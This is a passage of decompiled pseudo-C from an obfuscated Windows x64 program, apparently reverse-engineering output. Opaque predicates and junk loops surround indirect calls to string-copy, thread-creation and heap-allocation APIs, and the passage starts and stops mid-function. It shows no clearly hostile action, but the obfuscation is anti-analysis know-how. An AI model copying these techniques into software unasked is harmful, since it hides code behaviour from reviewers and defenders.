                       ((uVar41 * 0x27) / 0x1fd) * -0x1fd + uVar29 % 0x1fd;
              auVar4._8_8_ = 0;
              auVar4._0_8_ = uVar41;
              bVar48 = uVar30 % 0xfb ==
                       uVar40 + SUB168(auVar3 * ZEXT816(0x105197f7d734042),8) * -0xfb &&
                       (((int)uVar30 + (int)(uVar30 / 0x1fd) * -0x1fd ^
                        (int)uVar41 + SUB164(auVar4 * ZEXT816(0x80c121b28bd1bb),8) * -0x1fd) &
                       0xffffU) == 0;
              uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0xf721889;
              uVar27 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0xf721889;
              uVar37 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ uVar37 ^ 0x28536656;
              if ((uVar37 + 0xa48d7f21 + (uVar37 ^ uVar37 + 0xa48d7f21) * -0x5b7280df >> 9 & 1) == 0
                 ) {
                bVar48 = bVar48 && uVar14 + 0x9fee10e7 +
                                   (uVar14 ^ uVar14 + 0x9fee10e7) * -0x6011ef19 ==
                                   uVar27 + 0x9fee10e7 +
                                   (uVar27 ^ uVar27 + 0x9fee10e7) * -0x6011ef19;
              }
              uVar14 = *(int *)((longlong)auStack_68 + lVar17 + 0x14e4) + 0x59d7ae83U ^ 0xc6256534;
              uVar27 = *(int *)((longlong)auStack_68 + lVar17 + 0x14e4) + 0x59d7ae83U ^ 0xc6256534;
              uVar37 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0x5e010575;
              uVar38 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0x5e010575;
              DAT_1400c3820 = uVar42;
              if (!(bool)((bVar48 | (uVar14 * -0x69a24800 | uVar14 * -0x600d3449 >> 0x15) ==
                                    (uVar27 * -0x69a24800 | uVar27 * -0x600d3449 >> 0x15) + 1) &
                         (bVar48 | uVar37 + 0xa4830bb5 +
                                   (uVar37 ^ uVar37 + 0xa4830bb5) * -0x5b7cf44b ==
                                   uVar38 + 0xa4830bb5 +
                                   (uVar38 ^ uVar38 + 0xa4830bb5) * -0x5b7cf44b))) {
                *(undefined8 *)(puVar35 + -8) = 0x14008198d;
                lVar18 = FUN_1400a69b0();
                lVar18 = -lVar18;
                puVar28 = (uint *)(puVar35 + lVar18);
                *(undefined8 *)(puVar35 + lVar18 + -8) = 0x14008199d;
                lVar19 = FUN_1400a69b0();
                lVar19 = -lVar19;
                pdVar32 = (double *)(puVar35 + lVar19 + lVar18);
                *(undefined8 *)(puVar35 + lVar19 + lVar18 + -8) = 0x1400819ad;
                lVar20 = FUN_1400a69b0();
                lVar20 = -lVar20;
                *puVar28 = 0xdefb3cd9;
                uVar14 = (*puVar28 ^ 0x19746908) * -0x61c8864f;
                uVar14 = uVar14 ^ uVar14 >> 7;
                *pdVar32 = (double)(int)uVar14;
                *puVar28 = (uint)(longlong)*pdVar32;
                puVar35[lVar20 + lVar19 + lVar18] = 0x6c;
                puVar35[lVar20 + lVar19 + lVar18 + 1] = 0x5c;
                puVar35[lVar20 + lVar19 + lVar18 + 2] = 0x12;
                puVar35[lVar20 + lVar19 + lVar18 + 3] = 0xc;
                uVar43 = CONCAT44(uVar14,uVar14);
                *(undefined8 *)(puVar35 + lVar20 + lVar19 + lVar18 + -8) = 0x140081a07;
                lVar21 = FUN_1400a69b0();
                *(undefined8 *)(puVar35 + ((lVar20 + lVar19 + lVar18) - lVar21)) = uVar43;
              }
              *(int *)((longlong)auStack_68 + lVar17 + 0x14e0) =
                   (int)auStack_68 + iVar13 + 0x1687a5eb;
              goto LAB_1400888f8;
            }
            uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                     (int)auStack_68 + 0x14eb + iVar13 ^ 0xabaaae9b;
            uVar27 = uVar14 + 0x320bd754;
            *(bool *)((longlong)auStack_68 + lVar17 + 0x1050) =
                 (uVar27 + (uVar14 ^ uVar27) * 0x320bd755 & 1) == 0;
            if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1050) & 1) == 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
                *(bool *)((longlong)auStack_68 + lVar17 + 0x104c) =
                     uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
              } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x104c) & 1) != 0);
            }
            *(int *)((longlong)auStack_68 + lVar17 + 0x14dc) =
                 (int)auStack_68 + iVar13 + -0x3ceb1e27;
            pWVar39 = *(LPCWSTR *)((longlong)auStack_68 + lVar17 + 0xfe0);
            lpString1 = *(LPWSTR *)((longlong)auStack_68 + lVar17 + 0xfe8);
            uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                     (int)auStack_68 + 0x14eb + iVar13 ^ 0x18d61b84;
            uVar27 = uVar14 + 0x7340e524;
            *(bool *)((longlong)auStack_68 + lVar17 + 0x1048) =
                 (uVar27 + (uVar14 ^ uVar27) * 0x7340e525 >> 0x13 & 1) == 0;
            if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1048) & 1) == 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
                *(bool *)((longlong)auStack_68 + lVar17 + 0x1044) =
                     uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
              } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1044) & 1) != 0);
            }
            uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                     (int)auStack_68 + 0x14eb + iVar13 ^ 0x94a55978;
            uVar27 = uVar14 + 0x20fdad6d;
            *(bool *)((longlong)auStack_68 + lVar17 + 0x1040) =
                 (uVar27 + (uVar14 ^ uVar27) * 0x20fdad6d >> 0x12 & 1) == 0;
            if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1040) & 1) == 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
                *(bool *)((longlong)auStack_68 + lVar17 + 0x103c) =
                     uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
              } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x103c) & 1) != 0);
            }
            *(int *)((longlong)auStack_68 + lVar17 + 0x14e0) =
                 (int)auStack_68 + iVar13 + -0x287eade3;
            uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                     (int)auStack_68 + 0x14eb + iVar13 ^ 0x7f4d6543;
            uVar27 = uVar14 + 0x142cafef;
            *(bool *)((longlong)auStack_68 + lVar17 + 0x1038) =
                 (uVar27 + (uVar14 ^ uVar27) * 0x142cafef >> 0xb & 1) == 0;
            if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1038) & 1) == 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
                *(bool *)((longlong)auStack_68 + lVar17 + 0x1034) =
                     uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
              } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1034) & 1) != 0);
            }
            *(int *)((longlong)auStack_68 + lVar17 + 0x14e0) = (int)auStack_68 + iVar13 + 0x12b4cfe1
            ;
            *(undefined8 *)(puVar35 + -0x28) = 0x140081d76;
            lstrcpynW(lpString1,pWVar39,0x200);
            uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                     (int)auStack_68 + 0x14eb + iVar13 ^ 0xfd6fd404;
            uVar27 = uVar14 + 0x1321a12d;
            *(bool *)((longlong)auStack_68 + lVar17 + 0x1030) =
                 (uVar27 + (uVar14 ^ uVar27) * 0x1321a12d >> 10 & 1) == 0;
            if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1030) & 1) == 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
                *(bool *)((longlong)auStack_68 + lVar17 + 0x102c) =
                     uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
              } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x102c) & 1) != 0);
            }
            uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                     (int)auStack_68 + 0x14eb + iVar13 ^ 0x837b893c;
            uVar27 = uVar14 + 0x1e686dcd;
            *(bool *)((longlong)auStack_68 + lVar17 + 0x1028) =
                 (uVar27 + (uVar14 ^ uVar27) * 0x1e686dcd >> 0x1a & 1) == 0;
            if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1028) & 1) == 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
                *(bool *)((longlong)auStack_68 + lVar17 + 0x1024) =
                     uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
              } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1024) & 1) != 0);
            }
            *(int *)((longlong)auStack_68 + lVar17 + 0x14d4) = (int)auStack_68 + iVar13 + -0xaadf47;
            uVar43 = *(undefined8 *)((longlong)auStack_68 + lVar17 + 0xfd8);
            uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                     (int)auStack_68 + 0x14eb + iVar13 ^ 0x6364ce9b;
            uVar27 = uVar14 + 0x50855ec5;
            *(bool *)((longlong)auStack_68 + lVar17 + 0x1020) =
                 (uVar27 + (uVar14 ^ uVar27) * 0x50855ec5 >> 3 & 1) == 0;
            if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1020) & 1) == 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
                *(bool *)((longlong)auStack_68 + lVar17 + 0x101c) =
                     uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
              } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x101c) & 1) != 0);
            }
            uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                     (int)auStack_68 + 0x14eb + iVar13 ^ 0x992c905e;
            uVar27 = uVar14 + 0x4c2e7cb5;
            *(bool *)((longlong)auStack_68 + lVar17 + 0x1018) =
                 (uVar27 + (uVar14 ^ uVar27) * 0x4c2e7cb5 >> 0x18 & 1) == 0;
            if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1018) & 1) == 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
                *(bool *)((longlong)auStack_68 + lVar17 + 0x1014) =
                     uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
              } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1014) & 1) != 0);
            }
            *(int *)((longlong)auStack_68 + lVar17 + 0x14dc) = (int)auStack_68 + iVar13 + 0x1ea2a9b3
            ;
            lVar18 = *(longlong *)((longlong)auStack_68 + lVar17 + 0xfe8);
            *(bool *)((longlong)auStack_68 + lVar17 + 0x1010) =
                 ((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                   (int)auStack_68 + 0x14eb + iVar13 ^ 0xd2f231f7) * -0x77466280 >> 0x1e & 1) == 0;
            if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1010) & 1) == 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
                *(bool *)((longlong)auStack_68 + lVar17 + 0x100c) =
                     uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
              } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x100c) & 1) != 0);
            }
            *(bool *)((longlong)auStack_68 + lVar17 + 0x1008) =
                 ((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                   (int)auStack_68 + 0x14eb + iVar13 ^ 0xbf779382) * 0x7a999a80 >> 0x15 & 1) == 0;
            if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1008) & 1) == 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
                *(bool *)((longlong)auStack_68 + lVar17 + 0x1004) =
                     uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
              } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1004) & 1) != 0);
            }
            *(int *)((longlong)auStack_68 + lVar17 + 0x14dc) = (int)auStack_68 + iVar13 + 0x9162edd;
            *(code **)((longlong)auStack_68 + lVar17 + 0xe28) = lstrcpynA_exref;
            UNRECOVERED_JUMPTABLE_00 = *(code **)((longlong)auStack_68 + lVar17 + 0xe28);
            *(undefined8 *)(puVar35 + -0x28) = 0x1400821e8;
            (*UNRECOVERED_JUMPTABLE_00)(lVar18 + 0xc00,uVar43,0x10);
            *(int *)((longlong)auStack_68 + lVar17 + 0x14e0) =
                 (int)auStack_68 + iVar13 + -0x63186359;
            uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                     (int)auStack_68 + 0x14eb + iVar13 ^ 0xc5618c17;
            uVar27 = uVar14 + 0xc31a1a47;
            *(bool *)((longlong)auStack_68 + lVar17 + 0x1000) =
                 (uVar27 + (uVar14 ^ uVar27) * -0x3ce5e5b9 >> 3 & 1) == 0;
            if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1000) & 1) == 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
              } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
            }
            *(int *)((longlong)auStack_68 + lVar17 + 0x14d0) =
                 (int)auStack_68 + iVar13 + -0x2935f57f;
            *(undefined4 *)(*(longlong *)((longlong)auStack_68 + lVar17 + 0xfe8) + 0xc10) = 3;
            uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                     (int)auStack_68 + 0x14eb + iVar13 ^ 0x49958f25;
            uVar27 = uVar14 + 0x5aa1dda5;
            if ((uVar27 + (uVar14 ^ uVar27) * 0x5aa1dda5 >> 3 & 1) != 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
              } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
            }
            uVar41 = (longlong)auStack_68 + lVar17 + 0x14eb;
            uVar37 = (uint)uVar41;
            uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ uVar37 ^ 0x6ae1cf69;
            uVar42 = DAT_1400c3820 +
                     uVar14 + 0x31e0744c + (uVar14 ^ uVar14 + 0x31e0744c) * 0x31e0744d;
            uVar41 = (uVar41 & 0xffffffff) * 0x22;
            uVar30 = (ulonglong)*(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) * 0x1f;
            uVar29 = (ulonglong)DAT_1400c3820 * 3;
            uVar40 = uVar41 + uVar29 + uVar30;
            auVar5._8_8_ = 0;
            auVar5._0_8_ = uVar40;
            uVar45 = uVar41 % 0x1fd + uVar29 % 0x1fd + uVar30 % 0x1fd;
            auVar6._8_8_ = 0;
            auVar6._0_8_ = uVar45;
            bVar48 = uVar40 % 0xfb == (uVar41 % 0xfb + uVar29 % 0xfb + uVar30 % 0xfb) % 0xfb &&
                     (((int)uVar40 + SUB164(auVar5 * ZEXT816(0x80c121b28bd1bb),8) * -0x1fd ^
                      (int)uVar45 + SUB164(auVar6 * ZEXT816(0x80c121b28bd1bb),8) * -0x1fd) & 0xffffU
                     ) == 0;
            uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0xa51e7f8a;
            uVar27 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0xa51e7f8a;
            uVar37 = (*(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ uVar37 ^ 0x10d0d375) *
                     0x7df54711;
            if (((uVar37 >> 0x15 ^ uVar37 >> 1) & 1) == 0) {
              bVar48 = bVar48 && (uVar14 * -0x6d2a9680 ^ uVar14 * -0x2da552d >> 0xd) ==
                                 (uVar27 * -0x6d2a9680 ^ uVar27 * -0x2da552d >> 0xd);
            }
            uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0xc4277cfb;
            uVar27 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0xc4277cfb;
            uVar37 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0xa2cf223a;
            uVar38 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0xa2cf223a;
            puVar36 = puVar35;
            DAT_1400c3820 = uVar42;
            if (!(bool)((bVar48 | uVar14 + 0xca4aef6b + (uVar14 ^ uVar14 + 0xca4aef6b) * -0x35b51095
                                  == uVar27 + 0xca4aef6c +
                                     (uVar27 ^ uVar27 + 0xca4aef6b) * -0x35b51095) &
                       (bVar48 | (uVar37 * 0x27888380 ^ uVar37 * 0x1c4f1107 >> 0xd) ==
                                 (uVar38 * 0x27888380 ^ uVar38 * 0x1c4f1107 >> 0xd)))) {
              *(undefined8 *)(puVar35 + -8) = 0x140082614;
              lVar18 = FUN_1400a69b0();
              lVar18 = -lVar18;
              puVar28 = (uint *)(puVar35 + lVar18);
              *(undefined8 *)(puVar35 + lVar18 + -8) = 0x140082624;
              lVar19 = FUN_1400a69b0();
              lVar19 = -lVar19;
              pdVar32 = (double *)(puVar35 + lVar19 + lVar18);
              *(undefined8 *)(puVar35 + lVar19 + lVar18 + -8) = 0x140082634;
              lVar20 = FUN_1400a69b0();
              lVar20 = -lVar20;
              *puVar28 = 0x9e1df4a8;
              uVar14 = (*puVar28 ^ 0x86f4dd4e) * -0x61c8864f;
              uVar14 = uVar14 ^ uVar14 >> 7;
              *pdVar32 = (double)(int)uVar14;
              *puVar28 = (uint)(longlong)*pdVar32;
              puVar35[lVar20 + lVar19 + lVar18] = 0x27;
              puVar35[lVar20 + lVar19 + lVar18 + 1] = 0x47;
              puVar35[lVar20 + lVar19 + lVar18 + 2] = 0xd;
              puVar35[lVar20 + lVar19 + lVar18 + 3] = 2;
              uVar43 = CONCAT44(uVar14,uVar14);
              *(undefined8 *)(puVar35 + lVar20 + lVar19 + lVar18 + -8) = 0x14008268e;
              lVar21 = FUN_1400a69b0();
              puVar36 = puVar35 + -lVar21 + lVar20 + lVar19 + lVar18;
              *(undefined8 *)(puVar35 + -lVar21 + lVar20 + lVar19 + lVar18) = uVar43;
            }
            uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                     (int)auStack_68 + 0x14eb + iVar13 ^ 0xf70ef351;
            uVar27 = uVar14 + 0x3d94f5cc;
            if ((uVar27 + (uVar14 ^ uVar27) * 0x3d94f5cd >> 0x15 & 1) != 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
              } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
            }
            *(int *)((longlong)auStack_68 + lVar17 + 0x14d4) =
                 (int)auStack_68 + iVar13 + -0x7b05cc7b;
            *(code **)((longlong)auStack_68 + lVar17 + 0xdf0) = CreateThread_exref;
            UNRECOVERED_JUMPTABLE_00 = *(code **)((longlong)auStack_68 + lVar17 + 0xdf0);
            *(undefined4 *)(puVar36 + -0x10) = 0;
            *(undefined8 *)(puVar36 + -8) = 0;
            *(undefined8 *)(puVar36 + -0x38) = 0x140082775;
            uVar43 = (*UNRECOVERED_JUMPTABLE_00)(0,0,FUN_140089170);
            *(undefined8 *)((longlong)auStack_68 + lVar17 + 0xfc8) = uVar43;
            *(code **)((longlong)auStack_68 + lVar17 + 0xe38) = GetProcessHeap_exref;
            UNRECOVERED_JUMPTABLE_00 = *(code **)((longlong)auStack_68 + lVar17 + 0xe38);
            *(undefined8 *)(puVar36 + -0x28) = 0x14008279b;
            uVar43 = (*UNRECOVERED_JUMPTABLE_00)();
            uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                     (int)auStack_68 + 0x14eb + iVar13 ^ 0xf7e7dd70;
            if (((uVar14 * 0x3e6e4280 ^ uVar14 * -0x1983237b >> 0xd) >> 0x12 & 1) != 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
              } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
            }
            if ((((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                  (int)auStack_68 + 0x14eb + iVar13) + 0x7af87476 ^ 0xd4e7089c) * -0x51e08315 >>
                 0x16 & 1) != 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
              } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
            }
            *(int *)((longlong)auStack_68 + lVar17 + 0x14c8) =
                 (int)auStack_68 + iVar13 + -0x75bc5913;
            *(code **)((longlong)auStack_68 + lVar17 + 0xe40) = HeapAlloc_exref;
            UNRECOVERED_JUMPTABLE_00 = *(code **)((longlong)auStack_68 + lVar17 + 0xe40);
            *(undefined8 *)(puVar36 + -0x28) = 0x14008290c;
            uVar43 = (*UNRECOVERED_JUMPTABLE_00)(uVar43,8,0xc14);
            *(undefined8 *)((longlong)auStack_68 + lVar17 + 0xff8) = uVar43;
            if ((((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                  (int)auStack_68 + 0x14eb + iVar13) + 0xa9532fdd ^ 0xbbe1466d) * -0x6cb27800 >>
                 0x15 & 1) != 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
              } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
            }
            if (((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                  (int)auStack_68 + 0x14eb + iVar13 ^ 0xea4eaf56) * -0x6bdb6a80 >> 0x1d & 1) != 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
              } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
            }
            *(int *)((longlong)auStack_68 + lVar17 + 0x14d0) =
                 (int)auStack_68 + iVar13 + -0x2872556d;
            if (*(longlong *)((longlong)auStack_68 + lVar17 + 0xff8) == 0) {
              if ((((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                    (int)auStack_68 + 0x14eb + iVar13) + 0xdbef19b7 ^ 0x75f4a042) * -0x51e4460b >>
                   0x1a & 1) != 0) {
                uVar14 = 0;
                do {
                  uVar14 = uVar14 + 1;
                } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
              }
              *(int *)((longlong)auStack_68 + lVar17 + 0x14dc) =
                   (int)auStack_68 + iVar13 + 0x20dcc679;
              goto LAB_1400888f8;
            }
            uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                     (int)auStack_68 + 0x14eb + iVar13 ^ 0x272e6281;
            uVar27 = uVar14 + 0x90f233ff;
            if ((uVar27 + (uVar14 ^ uVar27) * -0x6f0dcc01 >> 1 & 1) != 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
              } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
            }
            if (((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                  (int)auStack_68 + 0x14eb + iVar13 ^ 0x6ccca241) * 0x5b79f880 >> 0x15 & 1) != 0) {
              *(undefined1 **)((longlong)auStack_68 + lVar17 + 0xf08) = &LAB_140082b99;
              UNRECOVERED_JUMPTABLE_00 = *(code **)((longlong)auStack_68 + lVar17 + 0xf08);
                    /* WARNING: Could not recover jumptable at 0x000140082b97. Too many branches */
                    /* WARNING: Treating indirect jump as call */
              (*UNRECOVERED_JUMPTABLE_00)(0,UNRECOVERED_JUMPTABLE_00);
              return;
            }
            *(int *)((longlong)auStack_68 + lVar17 + 0x14d8) =
                 (int)auStack_68 + iVar13 + -0x473ea57b;
            if ((((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                  (int)auStack_68 + 0x14eb + iVar13) + 0x63d4c36f ^ 0xf63ebd86) * -0x6a158117 >>
                 0x1b & 1) != 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
              } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
            }
            *(int *)((longlong)auStack_68 + lVar17 + 0x14e0) = (int)auStack_68 + iVar13 + 0x60fedf57
            ;
            lVar18 = *(longlong *)((longlong)auStack_68 + lVar17 + 0xff8);
            uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                     (int)auStack_68 + 0x14eb + iVar13 ^ 0x3bc87950;
            uVar27 = uVar14 + 0x66e9bd0c;
            if ((uVar27 + (uVar14 ^ uVar27) * 0x66e9bd0d >> 5 & 1) != 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
              } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
            }
            *(int *)((longlong)auStack_68 + lVar17 + 0x14d0) = (int)auStack_68 + iVar13 + 0x4ff871c3
            ;
            if (((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                  (int)auStack_68 + 0x14eb + iVar13 ^ 0xd1ffb33f) * -0x4abd679d >> 0x12 & 1) != 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
              } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
            }
            if (((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                  (int)auStack_68 + 0x14eb + iVar13 ^ 0x74af978f) * -0xe4c6e89 >> 0x13 & 1) != 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
              } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
            }
            *(int *)((longlong)auStack_68 + lVar17 + 0x14e0) =
                 (int)auStack_68 + iVar13 + -0x7b058455;
            *(code **)((longlong)auStack_68 + lVar17 + 0xe30) = lstrcpynW_exref;
            UNRECOVERED_JUMPTABLE_00 = *(code **)((longlong)auStack_68 + lVar17 + 0xe30);
            *(undefined8 *)(puVar36 + -0x28) = 0x140082e93;
            (*UNRECOVERED_JUMPTABLE_00)(lVar18 + 0x400,DAT_1400ab108,0x200);
            uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                     (int)auStack_68 + 0x14eb + iVar13 ^ 0x55666ca8;
            uVar27 = uVar14 + 0x5736a43c;
            if ((uVar27 + (uVar14 ^ uVar27) * 0x5736a43d >> 8 & 1) != 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
              } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
            }
            if ((((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                  (int)auStack_68 + 0x14eb + iVar13) + 0x3e767630 ^ 0xafafde35) * -0x6e2657fb >>
                 0x19 & 1) != 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
              } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
            }
            *(int *)((longlong)auStack_68 + lVar17 + 0x14e0) = (int)auStack_68 + iVar13 + 0x7a9caa15
            ;
            lVar18 = *(longlong *)((longlong)auStack_68 + lVar17 + 0xff8);
            puVar34 = puVar36;
            lVar19 = DAT_1400ab110;
            if ((((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                  (int)auStack_68 + 0x14eb + iVar13) + 0x9b09a104 ^ 0x810a302) * -0x37efc800 >> 0x19
                & 1) != 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
              } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
              uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4);
              uVar38 = (int)auStack_68 + 0x14eb + iVar13;
              uVar37 = uVar14 + (*(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^
                                *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4));
              uVar27 = (*(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ uVar38) + 0x66a55e15 ^
                       0x7879d1aa;
              uVar42 = DAT_1400c3820 + (uVar27 * -0x1b820800 | uVar27 * 0x1edc8fbf >> 0x15);
              bVar26 = (byte)DAT_1400c3820 ^ (byte)uVar38;
              bVar25 = bVar26 & 0x1f;
              bVar26 = bVar26 & 0x1f;
              bVar48 = (ulonglong)
                       (((uVar14 << bVar25 | uVar14 >> 0x20 - bVar25) ^ uVar14 >> 0xd) * 0x152217c3)
                       % 0xffd ==
                       (ulonglong)
                       (((uVar37 << bVar26 | uVar37 >> 0x20 - bVar26) ^ uVar37 >> 0xd) * 0xbc118b3)
                       % 0xffd;
              uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0xccc0e3e9;
              uVar27 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0xccc0e3e9;
              if ((((*(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ uVar38) + 0xed90b40e ^
                   0x1a3829) * 0x54613800 >> 0x15 & 1) == 0) {
                bVar48 = bVar48 && (uVar14 * -0x694de080 ^ uVar14 * 0x72d643f >> 0xd) ==
                                   (uVar27 * -0x694de080 ^ uVar27 * 0x72d643f >> 0xd);
              }
              uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0xb591e83e;
              uVar27 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0xb591e83e;
              uVar37 = *(int *)((longlong)auStack_68 + lVar17 + 0x14e4) + 0xe48fc046U ^ 0x38b990f;
              uVar38 = *(int *)((longlong)auStack_68 + lVar17 + 0x14e4) + 0xe48fc046U ^ 0x38b990f;
              DAT_1400c3820 = uVar42;
              if (!(bool)((bVar48 | (uVar14 * -0x59f9c280 ^ uVar14 * -0x5ab3f385 >> 0xd) ==
                                    (uVar27 * -0x59f9c280 ^ uVar27 * -0x5ab3f385 >> 0xd) + 1) &
                         (bVar48 | (uVar37 * 0x22ca4800 | uVar37 * -0x18fba6b7 >> 0x15) ==
